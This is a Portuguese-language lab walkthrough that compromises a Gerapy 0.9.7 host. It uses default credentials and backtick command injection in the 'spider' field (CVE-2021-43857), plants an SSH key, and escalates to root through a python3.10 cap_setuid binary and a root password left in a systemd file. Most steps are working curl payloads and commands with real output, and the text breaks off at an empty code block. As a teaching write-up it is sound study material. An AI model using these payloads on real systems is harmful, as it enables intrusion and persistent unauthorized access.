---
tags: [ctf, walkthrough, didatico, gerapy, cve-2021-43857, cve-2021-32849, capabilities, systemd, oscp]
alvo: 192.168.134.24
servico: Gerapy 0.9.7 (porta 8000)
cve: CVE-2021-43857, CVE-2021-32849
nivel: intermediario
status: comprometido (root)
---

# Walkthrough Didático — Gerapy RCE + Escalação via Capabilities (CVE-2021-43857)

> 🎯 **Objetivo deste documento:** explicar passo a passo, como se fosse a primeira vez, todo o raciocínio e os comandos usados para comprometer o host `192.168.134.24`. Não é um relatório para cliente — é material de estudo. Como não tiramos print da tela durante esta sessão, cada passo mostra o **comando executado** seguido da **saída real obtida**, no lugar da imagem. Além disso, cada comando vem com a **explicação parâmetro por parâmetro**, para você entender *como* o comando foi montado e não só copiá-lo.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`pwn_key.pub`).

---

## Índice

1. [Pré-requisitos](#1-pré-requisitos)
2. [Como pensar — cadeia de exploração](#2-como-pensar--cadeia-de-exploração)
3. [Fase 1 — Reconhecimento (Nmap)](#3-fase-1--reconhecimento-nmap)
4. [Fase 2 — Enumeração da aplicação web](#4-fase-2--enumeração-da-aplicação-web)
5. [Fase 3 — Busca de exploit (CVE-2021-43857)](#5-fase-3--busca-de-exploit-cve-2021-43857)
6. [Fase 4 — Entendendo a vulnerabilidade](#6-fase-4--entendendo-a-vulnerabilidade)
7. [Fase 5 — Autenticação e preparação do exploit](#7-fase-5--autenticação-e-preparação-do-exploit)
8. [Fase 6 — Explorando o RCE (com troubleshooting)](#8-fase-6--explorando-o-rce-com-troubleshooting)
9. [Fase 7 — Acesso SSH persistente e flag de usuário](#9-fase-7--acesso-ssh-persistente-e-flag-de-usuário)
10. [Fase 8 — Escalação de privilégios (Capabilities)](#10-fase-8--escalação-de-privilégios-capabilities)
11. [Fase 9 — Segundo vetor: credenciais no systemd](#11-fase-9--segundo-vetor-credenciais-no-systemd)
12. [Cadeia de exploração resumida](#12-cadeia-de-exploração-resumida)
13. [Tabela de causa-raiz e correção](#13-tabela-de-causa-raiz-e-correção)
14. [Checklist — o que sempre observar](#14-checklist--o-que-sempre-observar)
15. [Glossário](#15-glossário)

---

## 1. Pré-requisitos

Ferramentas utilizadas nesta exploração. Todas estão disponíveis por padrão no Kali Linux:

| Ferramenta | Versão mínima | Finalidade neste lab |
|---|---|---|
| `nmap` | qualquer | Scan de portas e detecção de serviço |
| `curl` | qualquer | Interação manual com a API do Gerapy |
| `ssh-keygen` | qualquer | Geração de par de chaves SSH para acesso persistente |
| `ssh` | qualquer | Acesso remoto ao alvo após exploração |
| `searchsploit` / `exploitdb` | qualquer | Localização de exploit público |
| Python 3 (local) | 3.x | Leitura do exploit para entender o código |

**Configuração de rede:**
- IP do atacante (interface tun0): `192.168.45.205`
- IP do alvo: `192.168.134.24`

> ⚠️ **Não há dependências pip ou ferramentas externas**: nesta exploração decidimos explorar manualmente via `curl` em vez de usar o script Python do Exploit-DB, pois o script possui limitações que explicamos na [Fase 6](#8-fase-6--explorando-o-rce-com-troubleshooting).

---

## 2. Como pensar — cadeia de exploração

Antes de entrar nos comandos, o mapa mental completo desta máquina:

```
[Nmap] porta 8000 aberta
        ↓
[Fingerprint] Gerapy v0.9.7 identificado no header HTTP
        ↓
[searchsploit] CVE-2021-43857 → RCE autenticado via parâmetro "spider"
        ↓
[Login] admin:admin (credenciais padrão) → token de API
        ↓
[Criar projeto] POST /api/project/create (necessário para ter um projeto alvo)
        ↓
[RCE via injeção de backtick] POST /api/project/test/parse {"spider":"`comando`"}
        ↓
[Acesso] plantar chave SSH → shell como usuário "app" (uid=1000)
        ↓ Flag de usuário: /home/app/local.txt
[Enumeração privesc] getcap → python3.10 tem cap_setuid=ep
        ↓
[Escalação] python3.10 -c 'import os; os.setuid(0); os.system("bash")'
        ↓ Flag de root: /root/proof.txt

[Alternativa] /etc/systemd/system/app.service contém senha root em comentário
```

A lógica central desta máquina é simples: uma aplicação web com credenciais padrão, uma vulnerabilidade de injeção de comando bem documentada, e um binário Python com capability que o torna equivalente a setuid root. Cada passo decorre naturalmente do anterior.

---

## 3. Fase 1 — Reconhecimento (Nmap)

### O que fazer

**Objetivo:** identificar quais serviços estão expostos no alvo antes de qualquer outra ação. Nunca assuma o que está rodando — sempre confirme com evidência.

Dois passos: primeiro descobrir portas abertas rapidamente, depois extrair versão e scripts apenas nas portas encontradas.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.134.24
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia todas as 65535 portas TCP | Sem isso, o nmap só escaneia as ~1000 portas "comuns" por padrão — uma porta fora desse range (como a 8000 deste lab) seria ignorada |
| `--open` | Mostra apenas portas com estado `open` (descarta `closed` e `filtered`) | Reduz ruído na saída — só nos importa o que está acessível |
| `-T5` | Define o template de temporização mais agressivo (máxima velocidade) | Em labs controlados com latência baixa, é seguro usar T5 sem perder resultados |
| `--min-rate=5000` | Garante que ao menos 5000 pacotes por segundo sejam enviados | Combinado com T5, torna o scan de todas as portas muito mais rápido (~30s vs ~10min) |
| `-Pn` | Pula o ping/host discovery e assume que o host está ativo | Em labs, é comum o ICMP estar bloqueado por firewall — sem essa flag o nmap poderia reportar o host como "down" e não escanear nada |
| `-n` | Desativa resolução DNS reversa para cada IP | Acelera o scan (não espera timeout de DNS para cada porta) e evita vazamento de informação para servidores DNS externos |

### Saída obtida

```
PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt
```

### O que observar

Duas portas: **22** (SSH — vetor de acesso futuro) e **8000** (serviço HTTP alternativo — alvo principal). A porta 8000 é incomum para servidores web de produção, o que sugere uma aplicação em desenvolvimento ou framework rodando diretamente sem proxy reverso.

### Por quê

O scan de todas as portas primeiro e só depois o scan detalhado é uma prática fundamental: se você rodar `-sC -sV` em todas as 65535 portas ao mesmo tempo, o scan fica lento porque faz fingerprinting pesado em cada uma. A divisão em duas etapas (rápida geral → detalhada nas encontradas) economiza tempo sem perder cobertura.

---

**Agora o scan detalhado nas duas portas encontradas:**

```bash
nmap -p22,8000 -sC -sV -oN /tmp/nmap_192.168.134.24.txt 192.168.134.24
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,8000` | Restringe o scan exatamente às portas encontradas no passo anterior | Evitar re-escanear todas as 65535 — esses valores (`22` e `8000`) vieram da saída do nmap anterior |
| `-sC` | Executa scripts NSE padrão (detecção de título HTTP, métodos permitidos, headers de segurança, etc.) | É o que vai revelar o nome da aplicação (`Gerapy`) no título HTTP |
| `-sV` | Ativa detecção de versão do serviço | Revela a versão do Python e do WSGI server — informação crucial para correlacionar com CVEs |
| `-oN /tmp/nmap_192.168.134.24.txt` | Salva saída em formato texto legível no arquivo indicado | Permite reler os resultados sem precisar re-escanear, e serve como registro da exploração |

### Saída obtida

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b9:bc:8f:01:3f:85:5d:f9:5c:d9:fb:b6:15:a0:1e:74 (ECDSA)
|_  256 53:d9:7f:3d:22:8a:fd:57:98:fe:6b:1a:4c:ac:79:67 (ED25519)
8000/tcp open  http    WSGIServer 0.2 (Python 3.10.6)
|_http-title: Gerapy
|_http-server-header: WSGIServer/0.2 CPython/3.10.6
|_http-cors: GET POST PUT DELETE OPTIONS PATCH
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### O que observar

Quatro informações críticas:

1. **`WSGIServer/0.2 (Python 3.10.6)`** — é um servidor WSGI do Python rodando diretamente, sem nginx/Apache como proxy. Isso confirma uma aplicação Python.
2. **`http-title: Gerapy`** — o nome da aplicação está exposto no título. Gerapy é um gerenciador web de spiders Scrapy.
3. **Python 3.10.6** — versão exata do interpretador Python — relevante para a fase de escalação de privilégios.
4. **`http-cors: GET POST PUT DELETE OPTIONS PATCH`** — CORS muito permissivo, típico de aplicações em desenvolvimento sem hardening.

---

## 4. Fase 2 — Enumeração da aplicação web

### O que fazer

**Objetivo:** confirmar o que está rodando e verificar a versão exata do Gerapy antes de buscar exploits.

#### Como um humano veria isso no navegador

Abrir `http://192.168.134.24:8000` no browser mostra a tela de login do Gerapy:

```
┌─────────────────────────────────┐
│           G E R A P Y           │
│                                 │
│  Username: [____________]       │
│  Password: [____________]       │
│                                 │
│         [ Login ]               │
└─────────────────────────────────┘
```

Antes de tentar o login, um pentester olharia:
- **Título da aba / rodapé da página:** frequentemente expõe versão do CMS
- **Código fonte (`Ctrl+U`):** comentários, rotas de API, versão em variável JS
- **URL da página:** padrão `/` simples indica SPA (Single Page Application) com API separada

O `curl -sI` abaixo replica o que o browser faz na requisição inicial, mas retorna só os headers — mais rápido para extrair versão e tecnologia.

```bash
curl -sI http://192.168.134.24:8000/
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Modo silencioso (não mostra barra de progresso) | Torna a saída limpa para leitura |
| `-I` | Faz uma requisição HEAD (só retorna headers, sem corpo) | É mais rápido e menos invasivo para fingerprinting inicial — só queremos headers do servidor |

### Saída obtida

```
HTTP/1.1 405 Method Not Allowed
Server: WSGIServer/0.2 CPython/3.10.6
Content-Type: application/json
Allow: OPTIONS, GET
```

### O que observar

O status 405 para HEAD indica que o endpoint raiz só aceita GET/OPTIONS — é o comportamento padrão de uma API REST Django/DRF (Django REST Framework). O `Content-Type: application/json` confirma que estamos diante de uma API, não de uma aplicação com templates HTML tradicionais.

### Por quê

Confirmar que é uma API REST é importante para escolher as ferramentas certas: formulários com Hydra não vão funcionar, o login será via JSON (`Content-Type: application/json`).

---

## 5. Fase 3 — Busca de exploit (CVE-2021-43857)

### O que fazer

**Objetivo:** verificar se existe exploit público documentado para o Gerapy. Com o nome e a versão em mãos, o primeiro lugar para olhar é o Exploit-DB.

```bash
searchsploit gerapy
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `gerapy` | Termo de busca textual no banco local do Exploit-DB | O searchsploit busca por substring no título dos exploits — usar só o nome do software já é suficiente neste caso |

### Saída obtida

```
Exploit Title                                 |  Path
----------------------------------------------+---------------------------------
Gerapy 0.9.7 - Remote Code Execution (RCE)   | python/remote/50640.py
(Authenticated)                               |
```

**Referência:** https://www.exploit-db.com/exploits/50640

### O que observar

Um único resultado, exatamente para a versão 0.9.7 que identificamos. O "(Authenticated)" no título é importante: significa que precisamos de credenciais válidas para explorar. Isso não descarta o exploit — apenas acrescenta uma etapa de login antes da exploração.

### Por quê

`searchsploit` é sempre o primeiro lugar para checar antes de ir ao Google ou tentar exploração manual. O banco local é uma cópia do Exploit-DB e é consultado sem acesso à internet.

---

Copiar o exploit para análise:

```bash
searchsploit -m 50640
```

| Parâmetro | O que faz |
|---|---|
| `-m 50640` | Copia o exploit com ID 50640 para o diretório atual (evita trabalhar direto em `/usr/share/exploitdb/`) |

> **Não executado nesta máquina — referência didática apenas:** o script `50640.py` não foi rodado diretamente porque ele inicia seu próprio listener `nc` internamente e exige um projeto já criado no Gerapy. Optamos por exploração manual via `curl` para ter controle total sobre cada etapa. O script é lido apenas para entender a lógica da vulnerabilidade e identificar um problema de implementação que usamos no troubleshooting da Fase 6.

---

## 6. Fase 4 — Entendendo a vulnerabilidade

Antes de disparar qualquer comando, é essencial entender o que a vulnerabilidade faz e por que ela existe. Sem esse entendimento, quando algo falha você não sabe onde ajustar.

### O que é o Gerapy?

Gerapy é um painel web para gerenciar projetos de scraping com a biblioteca Scrapy (Python). Ele permite criar projetos, configurar spiders (robôs de coleta de dados) e executá-los remotamente. É muito usado internamente por equipes de dados.

### Por que existe a vulnerabilidade?

O endpoint `/api/project/{nome}/parse` foi criado para testar um spider de um projeto. O usuário informa o nome do spider e o Gerapy executa um subprocesso para rodar o spider e retornar os resultados.

O problema está em **como o nome do spider é passado para o subprocesso**. Em vez de usar uma API segura (ex: `subprocess.run(['gerapy', 'parse', nome_do_spider], ...)`), o Gerapy monta uma string de comando e a passa para o shell. Isso permite injeção de shell via backticks (`` ` ``).

**Analogia:** é como se um restaurante anotasse o seu pedido num papel e colasse esse papel diretamente no formulário da cozinha sem lavar as mãos — se você escrever algo fora do script, a cozinha executa mesmo assim.

O payload explorado é:
```json
{"spider": "`/bin/bash -c 'comando_malicioso'`"}
```

Quando o Gerapy interpola esse valor numa string de comando shell, o bash executa o conteúdo entre backticks antes de continuar. O conteúdo do campo `spider` nunca deveria ser interpretado pelo shell — deveria ser apenas um nome de spider.

### CVE-2021-43857 vs CVE-2021-32849

O lab menciona dois CVEs:
- **CVE-2021-43857**: vulnerabilidade de RCE autenticado no endpoint de parse (o que exploramos aqui). Referência NVD: https://nvd.nist.gov/vuln/detail/CVE-2021-43857
- **CVE-2021-32849**: variante anterior da mesma família de vulnerabilidades no Gerapy. Referência NVD: https://nvd.nist.gov/vuln/detail/CVE-2021-32849

Ambas são corrigidas na versão 0.9.8 do Gerapy.

---

## 7. Fase 5 — Autenticação e preparação do exploit

### O que fazer

**Objetivo:** obter um token de API válido e criar um projeto no Gerapy (necessário para que o endpoint de parse funcione).

#### 5.1 — Login com credenciais padrão

**Hipótese:** o Gerapy pode estar usando credenciais padrão. Aplicações de gerenciamento interno frequentemente não têm política de senha forte.

**Comando de verificação:**

```bash
curl -s -X POST http://192.168.134.24:8000/api/user/auth -H "Content-Type: application/json" -d '{"username":"admin","password":"admin"}'
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Modo silencioso | Remove barra de progresso |
| `-X POST` | Define o método HTTP como POST | A API de autenticação exige POST — GET retornaria 405 |
| `-H "Content-Type: application/json"` | Define o header de tipo de conteúdo | A API Django REST Framework rejeita requisições sem esse header com erro 415 (Unsupported Media Type) |
| `-d '{"username":"admin","password":"admin"}'` | Corpo da requisição em formato JSON com credenciais padrão | `admin:admin` é o primeiro par a testar em qualquer aplicação sem personalização visível |

### Saída obtida

```json
{"token":"08d7a4381b223a886160ab5dd8de4959e712f386"}
```

**Decisão:** login bem-sucedido. Token obtido: `08d7a4381b223a886160ab5dd8de4959e712f386`. Este token deve ser incluído em todas as requisições seguintes no header `Authorization: Token <valor>`.

#### Como um humano veria esse token no navegador

Um usuário comum nunca vê o token — para ele, simplesmente ficou "logado". Mas um pentester abre o DevTools (`F12`) e observa:

1. Aba **Network** → filtrar por `XHR` ou `Fetch`
2. Clicar na requisição `auth` → aba **Response**:
   ```json
   {"token": "08d7a4381b223a886160ab5dd8de4959e712f386"}
   ```
3. Nas requisições seguintes (ex: carregamento de projetos), aba **Request Headers**:
   ```
   Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386
   ```

Esse é o mecanismo de **autenticação stateless por token** (diferente de sessão por cookie). O Gerapy usa Django REST Framework com `TokenAuthentication` — a cada requisição, o browser envia o token no header, o servidor valida e responde. Sem o token, qualquer endpoint de API retorna `401 Unauthorized`. É por isso que o exploit precisa fazer o login primeiro: sem o token, não há como chamar `/api/project/test/parse`.

---

#### 5.2 — Verificar se já existe algum projeto

**Hipótese:** o endpoint de parse exige um projeto existente. Antes de criar um, verificamos se já há algum.

```bash
curl -s http://192.168.134.24:8000/api/project/index -H "Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386"
```

### Saída obtida

```json
[]
```

**Decisão:** nenhum projeto existe. É necessário criar um antes de explorar o endpoint de parse.

---

#### 5.3 — Criar um projeto

```bash
curl -s -X POST http://192.168.134.24:8000/api/project/create \
  -H "Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","description":"test"}'
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-X POST` | Método HTTP POST | Criação de recurso é sempre POST em APIs REST |
| `"name":"test"` | Nome do projeto | Este nome (`test`) será usado na URL do endpoint de parse: `/api/project/test/parse` — é importante guardar |
| `"description":"test"` | Campo obrigatório pela API | Sem ele, o Gerapy retorna erro de validação |

### Saída obtida

```json
{"id": 1, "name": "test", "description": "test", "egg": null, "configuration": null, "configurable": 1, "built_at": null, "generated_at": null, "clients": []}
```

**Decisão:** projeto criado com `id=1` e `name=test`. Anote ambos — o ID e o nome são usados em partes diferentes da API.

---

## 8. Fase 6 — Explorando o RCE (com troubleshooting)

### O que fazer

**Objetivo:** confirmar execução de código remoto via injeção no parâmetro `spider`, depois plantar uma chave SSH para acesso persistente.

#### 6.1 — Primeira tentativa (com ID do projeto) — falhou

Ao ler o script `50640.py` do Exploit-DB, o exploit usa o ID numérico do projeto na URL de parse:

```python
r5 = r.post(url + "/api/project/" + str(id) + "/parse", ...)
```

Seguindo essa lógica, tentamos:

```bash
curl -s -X POST http://192.168.134.24:8000/api/project/1/parse \
  -H "Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386" \
  -H "Content-Type: application/json" \
  -d '{"spider":"`id`"}'
```

### Saída obtida (falha)

```json
{
  "status": false,
  "message": "...\nFileNotFoundError: [Errno 2] No such file or directory: './projects/1'"
}
```

**O que observar:** o Gerapy tenta navegar para `./projects/1` (usando o ID como nome de diretório) mas esse diretório não existe no sistema. O projeto foi criado no banco de dados, mas o diretório físico correspondente nunca foi criado.

**Decisão:** usar o **nome** do projeto em vez do ID numérico na URL. O nome `test` que fornecemos ao criar o projeto é o identificador que o Gerapy usa para localizar o diretório físico.

---

#### 6.2 — Segunda tentativa (com nome do projeto) — funcionou

```bash
curl -s -X POST http://192.168.134.24:8000/api/project/test/parse \
  -H "Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386" \
  -H "Content-Type: application/json" \
  -d '{"spider":"`id`"}'
```

**Diferença em relação à tentativa anterior:** substituímos `/1/` por `/test/` na URL — usando o nome do projeto que usamos ao criá-lo.

### Saída obtida

```json
{
  "status": false,
  "message": "...\ngerapy: error: unrecognized arguments: gid=1000(app) groups=1000(app)"
}
```

### O que observar

A mensagem de erro contém `gid=1000(app) groups=1000(app)` — isso é a saída do comando `id`. O que aconteceu: os backticks em `` `id` `` foram interpretados pelo shell, o comando `id` foi executado, e sua saída (`uid=1000(app) gid=1000(app) groups=1000(app)`) foi passada como argumento para o binário `gerapy`. O Gerapy não reconheceu esse argumento e jogou o texto no erro. 

**Decisão:** RCE confirmado. O usuário de execução é `app` (uid=1000, gid=1000). Podemos executar comandos arbitrários no servidor.

---

## 9. Fase 7 — Acesso SSH persistente e flag de usuário

### O que fazer

**Objetivo:** em vez de usar um reverse shell (que exigiria um listener persistente), vamos plantar nossa chave pública SSH no servidor para ter acesso estável sem depender de conexão contínua.

#### 7.1 — Gerar par de chaves SSH

```bash
ssh-keygen -t rsa -b 2048 -f /tmp/pwn_key -N ""
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-t rsa` | Algoritmo RSA para o par de chaves | RSA 2048 bits é amplamente compatível com versões antigas de OpenSSH |
| `-b 2048` | Tamanho da chave em bits | 2048 bits oferece boa segurança com geração rápida |
| `-f /tmp/pwn_key` | Arquivo de saída da chave privada (a pública fica em `/tmp/pwn_key.pub`) | Salvar em `/tmp` mantém separado das chaves pessoais |
| `-N ""` | Passphrase vazia (sem senha na chave privada) | Para não precisar digitar senha ao usar a chave — aceitável em ambiente de lab |

### Saída obtida

```
Generating public/private rsa key pair.
Your identification has been saved in /tmp/pwn_key
Your public key has been saved in /tmp/pwn_key.pub
```

---

#### 7.2 — Plantar a chave pública via RCE

> ⚠️ **Ação destrutiva no alvo:** este comando sobrescreve o arquivo `~/.ssh/authorized_keys` do usuário `app` no servidor. Se já houvesse chaves legítimas lá, seriam removidas.

```bash
curl -s -X POST http://192.168.134.24:8000/api/project/test/parse \
  -H "Authorization: Token 08d7a4381b223a886160ab5dd8de4959e712f386" \
  -H "Content-Type: application/json" \
  -d '{"spider":"`mkdir -p ~/.ssh && echo \"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCw2fyo4Tz91Nbnnt0LHdeWli3h9D0Twu9o09HSX9ez61I8jRENAZAM+y4RSvOCf28QlhXjpVMMp/39f8oQKMKzB0WNMZuReahnq6c8ifpxFcYI2PPwYjp+LcCv36rssvhzWu21LrObUx+vObdpsWYjjBEwD6pAYJyvPQ11D2upfSJKq82c+1uYNwtcxIXKHXRdRYMR7/JX2xRbl0OE7PVFNOTwyQPY8wPWv1ZJMFIrp7g+WEP+1UJv5kPIX+iK/gsnQcFqyb7nqvNpt9dcIpht7itcPmtGfFyAdwyo9uqLeoMUPkG/8/tFtvWxe/nTxY2h9NM4/h24UWhYynCpRvvT pwn\" > ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys && echo done`"}'
```

### O que observar na saída

```json
{
  "status": false,
  "message": "...\nKeyError: 'Spider not found: done'"
}
```

A palavra `done` na mensagem de erro é a saída do `echo done` — o último comando da cadeia. Isso confirma que todos os comandos anteriores rodaram: `mkdir`, `echo` (escreveu a chave), `chmod` da pasta e `chmod` do arquivo.

---

#### 7.3 — Conectar via SSH e descobrir a flag de usuário

Antes de ler qualquer flag, é necessário listar os arquivos presentes para não assumir o nome — em labs OffSec o arquivo pode ser `local.txt`, `user.txt` ou `proof.txt`, dependendo da plataforma.

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "id && ls -la /home/app/"
```

### Saída obtida

```
uid=1000(app) gid=1000(app) groups=1000(app)
total 48
drwxr-x--- 6 app  app  4096 Jul 12 21:09 .
drwxr-xr-x 3 root root 4096 Jun 13  2023 ..
lrwxrwxrwx 1 root root    9 Jun 13  2023 .bash_history -> /dev/null
-rw-r--r-- 1 app  app   220 Jun 13  2023 .bash_logout
-rw-r--r-- 1 app  app  3771 Jun 13  2023 .bashrc
drwx------ 2 app  app  4096 Jul 12 21:09 .cache
drwxr-xr-x 5 app  app  4096 Jun 13  2023 gerapy
-rw-rw-r-- 1 app  app    33 Jul 12 20:46 local.txt
drwxr-xr-x 2 app  app  4096 Aug  3  2024 logs
-rw-r--r-- 1 app  app   807 Jun 13  2023 .profile
-rwxr-xr-x 1 app  app   109 Jun 13  2023 run.sh
drwx------ 2 app  app  4096 Jul 12 21:09 .ssh
```

### O que observar

O arquivo de flag é `local.txt` (padrão da plataforma OffSec para máquinas de prova de conceito). Com o nome confirmado:

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "cat /home/app/local.txt"
```

### Saída obtida

```
02a85610c2e673465cbe6ff76ebc3903
```

**Flag de usuário:** `02a85610c2e673465cbe6ff76ebc3903` (arquivo `/home/app/local.txt`)

---

## 10. Fase 8 — Escalação de privilégios (Capabilities)

### Por que chave SSH em vez de reverse shell?

Antes de continuar, é importante explicar a escolha de plantar uma chave SSH em vez de usar um reverse shell clássico:

| Critério | Reverse shell (`bash >& /dev/tcp/...`) | Chave SSH |
|---|---|---|
| **Exige listener constante** | Sim — `nc -lnvp 4455` precisa estar rodando | Não — conecta quando quiser |
| **Sobrevive queda de conexão** | Não — perde o acesso e precisa re-explorar | Sim — reconecta a qualquer momento |
| **Shell interativa completa** | Só após estabilizar com PTY | Sim, nativa |
| **Persistência** | Não — morre se o processo do Gerapy reiniciar | Sim — `authorized_keys` persiste no disco |

Em um pentest real com terminal interativo, o fluxo típico seria: reverse shell para acesso inicial → estabilizar com PTY → plantar chave SSH como persistência. Aqui pulamos direto para a chave SSH porque cada chamada ao Bash tool roda em subshell separado, tornando inviável manter um listener nc entre os passos.

### O que fazer

**Objetivo:** elevar privilégios de `app` (uid=1000) para `root` (uid=0).

#### 8.1 — Enumeração inicial de vetores de privesc

Três vetores são verificados em paralelo no mesmo comando:

- **`sudo -l`**: listar o que o usuário pode executar como root via sudo
- **`find -perm -4000`**: listar binários SUID (executam com UID do dono, geralmente root)
- **`getcap -r /`**: listar binários com Linux Capabilities — mecanismo mais granular que SUID, frequentemente esquecido em enumerações manuais. **Objetivo:** descobrir se algum binário recebeu permissões privilegiadas específicas (como `cap_setuid`) sem ser SUID completo.

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "sudo -l 2>&1; echo '---SUID---'; find / -perm -4000 -type f 2>/dev/null | grep -v snap; echo '---CAPS---'; getcap -r / 2>/dev/null"
```

### Saída obtida (saída truncada — a real inclui todos os binários SUID do sistema)

```
sudo: a terminal is required to read the password
---SUID---
/usr/bin/su
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/pkexec
/usr/bin/gpasswd
/usr/bin/fusermount3
/usr/bin/umount
/usr/bin/passwd
/usr/bin/mount
/usr/bin/sudo
---CAPS---
/usr/bin/python3.10 cap_setuid=ep
/usr/bin/ping cap_net_raw=ep
/usr/bin/mtr-packet cap_net_raw=ep
```

### O que observar

A linha crítica é:

```
/usr/bin/python3.10 cap_setuid=ep
```

Três informações nessa linha:
1. **`/usr/bin/python3.10`** — o binário Python 3.10 (o mesmo que o lab mencionou como Python 3.10.6 no nmap)
2. **`cap_setuid`** — esta capability específica permite que o processo chame a syscall `setuid()` para mudar seu UID para qualquer valor, incluindo 0 (root)
3. **`=ep`** — `e` de "effective" (ativa imediatamente ao executar o binário) e `p` de "permitted" (permitida para o processo)

**Por que isso é crítico:** normalmente só o root pode chamar `setuid(0)`. A capability `cap_setuid` delega essa permissão ao binário Python sem precisar fazer ele SUID. O efeito prático é o mesmo: quem executa esse Python pode se tornar root.

Referência GTFOBins para capabilities Python: https://gtfobins.github.io/gtfobins/python/#capabilities

---

#### 8.2 — Descobrir o arquivo de flag de root e explorar a capability

Antes de ler a flag, listar o conteúdo de `/root/` para confirmar o nome do arquivo:

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "python3.10 -c 'import os; os.setuid(0); os.system(\"ls -la /root/\")'"
```

### Saída obtida

```
uid=0(root) gid=1000(app) groups=1000(app)
total 36
drwx------  5 root root 4096 Jul 12 20:46 .
drwxr-xr-x 19 root root 4096 Jun 13  2023 ..
lrwxrwxrwx  1 root root    9 Jun 13  2023 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Oct 15  2021 .bashrc
drwxr-xr-x  3 root root 4096 Jun 13  2023 .local
-rw-r--r--  1 root root  161 Jul  9  2019 .profile
drwx------  2 root root 4096 Jun 13  2023 .ssh
-rw-------  1 root root   33 Jul 12 20:46 proof.txt
```

**O que observar:** a flag está em `proof.txt` (padrão OffSec para flag de root/admin). Com o nome confirmado:

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "python3.10 -c 'import os; os.setuid(0); os.system(\"id && cat /root/proof.txt\")'"
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `python3.10` | Usa especificamente o Python 3.10 — que tem a capability — e não qualquer python3 do PATH |
| `import os` | Importa o módulo de chamadas ao sistema operacional |
| `os.setuid(0)` | Chama a syscall `setuid(0)` — muda o UID efetivo do processo para 0 (root). Só funciona porque o binário tem `cap_setuid`. Sem a capability, isso lançaria `PermissionError` |
| `os.system("id && cat /root/proof.txt")` | Executa um shell filho já com UID 0, confirmando o escalonamento e lendo a flag de root |

### Saída obtida

```
uid=0(root) gid=1000(app) groups=1000(app)
9d0d4d6e8cd4ee242a0392812a157c76
```

**O que observar:** `uid=0(root)` confirma que somos root. Note que `gid` ainda é `1000(app)` — a capability `cap_setuid` muda o UID mas não o GID. Isso é suficiente para ler `/root/proof.txt`.

**Flag de root:** `9d0d4d6e8cd4ee242a0392812a157c76` (arquivo `/root/proof.txt`)

---

## 11. Fase 9 — Segundo vetor: credenciais no systemd

O lab menciona um segundo método de escalação: credenciais root expostas em arquivo de serviço do systemd. Este vetor é independente do anterior.

### O que fazer

**Objetivo:** enumerar arquivos de serviço do systemd em busca de configurações sensíveis.

**Hipótese:** o Gerapy está rodando como serviço — se foi configurado por alguém que colou a senha em comentário para "lembrar depois", ela estará no arquivo `.service`.

**Passo 1 — descobrir o nome do arquivo de serviço:**

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "python3.10 -c 'import os; os.setuid(0); os.system(\"find /etc/systemd/system/ -name *.service\")'"
```

### Saída obtida

```
/etc/systemd/system/app.service
/etc/systemd/system/multi-user.target.wants/app.service
```

**Decisão:** o arquivo de serviço é `/etc/systemd/system/app.service`. Com o nome confirmado, lemos o conteúdo.

**Passo 2 — ler o arquivo de serviço:**

**Comando de verificação:**

```bash
ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "python3.10 -c 'import os; os.setuid(0); os.system(\"cat /etc/systemd/system/app.service\")'"
```

> Nota: usamos `python3.10` com `setuid(0)` para ler o arquivo porque o `app.service` pode ter permissões restritas a root. Rodando como `app` diretamente, o arquivo pode não ser legível.

### Saída obtida

```ini
[Unit]
Description=Gerapy app service

# root:4!m?C%7k@Xb?XNH0!>6K

[Service]
User=app
Type=simple
ExecStart=/bin/bash /home/app/run.sh

[Install]
WantedBy=multi-user.target
```

### O que observar

A senha do root está em **texto claro** num comentário da seção `[Unit]`: `root:4!m?C%7k@Xb?XNH0!>6K`.

Provavelmente quem configurou o serviço colou as credenciais num comentário para não esquecer enquanto testava — uma prática péssima que deixou as credenciais permanentemente no sistema.

### Validar a senha com su

> ⚠️ **Senha em texto claro no shell:** o comando abaixo inclui a senha diretamente na linha de comando. Em ambientes reais, isso ficaria registrado no `~/.bash_history` do atacante e possivelmente nos logs do sistema. Em lab controlado é aceitável.

```bash
